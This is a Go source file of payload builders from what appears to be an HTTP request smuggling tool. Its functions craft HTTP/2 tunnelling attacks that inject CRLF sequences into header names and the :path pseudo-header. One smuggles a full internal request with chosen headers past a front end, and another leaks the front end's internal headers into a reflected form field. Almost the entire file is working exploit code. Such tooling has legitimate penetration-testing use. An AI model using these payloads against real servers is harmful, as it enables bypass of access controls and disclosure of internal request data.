package payloads

import (
	"fmt"
	"strings"

	"github.com/R0X4R/smuggler/pkg"
)

// TunnelLeak uses a CRLF in a header name to pull front-end headers into a reflected form field.
func TunnelLeak(t *pkg.Target, headers []string, path, param string, length int) H2Probe {
	if path == "" {
		path = "/"
	}
	if param == "" {
		param = "search"
	}
	fields := forwardable(headers)
	name := fmt.Sprintf("foo: bar\r\nContent-Length: %d\r\n\r\n%s=x", length, param)
	fields = append(fields, pkg.Header{Name: name, Value: "xyz"})
	body := []byte(param + "=" + strings.Repeat("A", 500+length))
	return H2Probe{Method: "POST", Path: path, Headers: fields, Body: body}
}

// TunnelAuth tunnels a full request in a header name of a short outer HEAD request.
func TunnelAuth(t *pkg.Target, headers []string, outerPath, tunnelPath string, internal []pkg.Header) H2Probe {
	fields := forwardable(headers)
	var name strings.Builder
	name.WriteString("foo: bar\r\n\r\n")
	fmt.Fprintf(&name, "GET %s HTTP/1.1\r\n", tunnelPath)
	for _, h := range internal {
		fmt.Fprintf(&name, "%s: %s\r\n", h.Name, h.Value)
	}
	name.WriteString("\r\n")
	fields = append(fields, pkg.Header{Name: name.String(), Value: "xyz"})
	if outerPath == "" {
		outerPath = "/"
	}
	return H2Probe{Method: "HEAD", Path: outerPath, Headers: fields}
}

// TunnelPath tunnels a GET through a CRLF injected into the :path pseudo-header.
func TunnelPath(t *pkg.Target, headers []string, outerPath, tunnelPath string) H2Probe {
	if outerPath == "" {
		outerPath = "/"
	}
	path := fmt.Sprintf("%s HTTP/1.1\r\nHost: %s\r\n\r\nGET %s HTTP/1.1\r\nFoo: bar", outerPath, t.HostHeader, tunnelPath)
	return H2Probe{Method: "HEAD", Path: path, Headers: forwardable(headers)}
}

// H2Get builds a plain HTTP/2 GET with the reusable headers.
func H2Get(path string, headers []string) H2Probe {
	return H2Probe{Method: "GET", Path: path, Headers: forwardable(headers)}
}
